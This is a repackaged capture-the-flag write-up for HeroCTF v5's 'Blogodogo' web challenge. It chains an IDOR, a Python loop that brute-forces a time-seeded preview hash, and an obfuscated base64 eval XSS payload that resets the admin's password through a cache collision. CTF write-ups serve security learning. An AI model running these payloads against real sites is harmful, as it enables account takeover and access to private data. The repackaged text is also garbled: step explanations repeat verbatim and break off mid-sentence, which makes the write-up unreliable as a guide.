# Blogodogo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76F74969D8756BE8`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Web/blogodogo/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Web/blogodogo/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

Try to see the content of the secret note of the administator user. You can deploy an instance on : https://deploy.heroctf.fr Format : <REDACTED_FLAG> Author : xanhacks

## Concept

Try to see the content of the secret note of the administator user. You can deploy an instance on : https://deploy.heroctf.fr Format : <REDACTED_FLAG> Author : xanhacks

## Objective

Reproduce the documented solution for Blogodogo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1
- Step 1 (command 2)
- Step 1 (command 3)
- Step 2

## Tools

python

## Phases

### analysis: Step 1

1. IDOR to find admin user 2. Guess PREVIEW_HASH based on time 3. Access to a referral code to register your account Find admin user using IDOR: http://dyn-01.heroctf.fr:13279/author/17 Then, you can list the admin's posts and find a secret post: You can't read it because its a draft, however you can abuse the preview function to see a draft (private) post. To do that, you need to have the correct preview_hash. Example: => http://dyn-01.heroctf.fr:13279/post/preview/ The preview_hash is generate

Documented artifact:
Secret blog post (draft)
Secret post!!

Posted by on 2023-05-13 02:53

### analysis: Step 1 (command 2)

1. IDOR to find admin user 2. Guess PREVIEW_HASH based on time 3. Access to a referral code to register your account Find admin user using IDOR: http://dyn-01.heroctf.fr:13279/author/17 Then, you can list the admin's posts and find a secret post: You can't read it because its a draft, however you can abuse the preview function to see a draft (private) post. To do that, you need to have the correct preview_hash. Example: => http://dyn-01.heroctf.fr:13279/post/preview/ The preview_hash is generate

```python
def generate_hash(timestamp=None):
    """Generate hash for post preview."""
    if timestamp:
        seed(timestamp)
    else:
        seed(int(datetime.now().timestamp()))

    return randbytes(32).hex()
```

### analysis: Step 1 (command 3)

1. IDOR to find admin user 2. Guess PREVIEW_HASH based on time 3. Access to a referral code to register your account Find admin user using IDOR: http://dyn-01.heroctf.fr:13279/author/17 Then, you can list the admin's posts and find a secret post: You can't read it because its a draft, however you can abuse the preview function to see a draft (private) post. To do that, you need to have the correct preview_hash. Example: => http://dyn-01.heroctf.fr:13279/post/preview/ The preview_hash is generate

```python
dt = datetime(year=2023, month=5,
        day=13, hour=2, minute=53, second=0)

timestamp = int(dt.timestamp()) + 2 * 3600 # UTC+2 !
for ts in range(timestamp, timestamp + 60):
    preview_hash = generate_hash(timestamp=ts)
    resp = requests.get(HOST + "/post/preview/" + preview_hash)
    if "Report a post" in resp.text:
        print(preview_hash)
        print(resp.text)
```

### analysis: Step 2

1. Injection javascript: XSS in your profile 2. Make sure your profile is in the cache using the same username of the admin 3. ATO using password reset on admin On our profile page, you have the following javascript snippet: You can set the custom URL in our profile to javascript:alert(), then use the snippet above to auto-click on the link on the page load. http://dyn-01.heroctf.fr:13279/profile#author-website -> Will trigger the alert by clicking on the link. However, this is only a self-XSS b

Documented artifact:

    addEventListener('DOMContentLoaded', (event) => {
        let hash = window.location.hash;
        if (hash !== '') {
            let button = document.getElementById(hash.slice(1));
            button.click();
        }
    });

### analysis: Step 2 (command 2)

1. Injection javascript: XSS in your profile 2. Make sure your profile is in the cache using the same username of the admin 3. ATO using password reset on admin On our profile page, you have the following javascript snippet: You can set the custom URL in our profile to javascript:alert(), then use the snippet above to auto-click on the link on the page load. http://dyn-01.heroctf.fr:13279/profile#author-website -> Will trigger the alert by clicking on the link. However, this is only a self-XSS b

```python
key_name_url = "profile_" + current_user.username.lower() + "_url"
key_name_username = "profile_" + current_user.username.lower() + "_username" 

cache_url, cache_username = redis_client.get(key_name_url), redis_client.get(key_name_username)
if not cache_url or not cache_username:
    redis_client.set(key_name_username, current_user.username)
```

### analysis: Step 2 (command 3)

1. Injection javascript: XSS in your profile 2. Make sure your profile is in the cache using the same username of the admin 3. ATO using password reset on admin On our profile page, you have the following javascript snippet: You can set the custom URL in our profile to javascript:alert(), then use the snippet above to auto-click on the link on the page load. http://dyn-01.heroctf.fr:13279/profile#author-website -> Will trigger the alert by clicking on the link. However, this is only a self-XSS b

```js
document.getElementById("username").value = "admin";
document.getElementById("new_password").value = "password";
document.getElementById("new_password_confirm").value = "password";
document.getElementById("submit").click()

// equals to:

javascript:eval(atob(`ZG9jdW1lbnQuZ2V0RWxlbWVudEJ5SWQoInVzZXJuYW1lIikudmFsdWUgPSAiYWRtaW4iOwpkb2N1bWVudC5nZXRFbGVtZW50QnlJZCgibmV3X3Bhc3N3b3JkIikudmFsdWUgPSAicGFzc3dvcmQiOwpkb2N1bWVudC5nZXRFbGVtZW50QnlJZCgibmV3X3Bhc3N3b3JkX2NvbmZpcm0iKS52YWx1ZSA9ICJwYXNzd29yZCI7CmRvY3VtZW50LmdldEVsZW1lbnRCeUlkKCJzdWJtaXQiKS5jbGljaygp`))
```

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Web/blogodogo/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Web/blogodogo/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
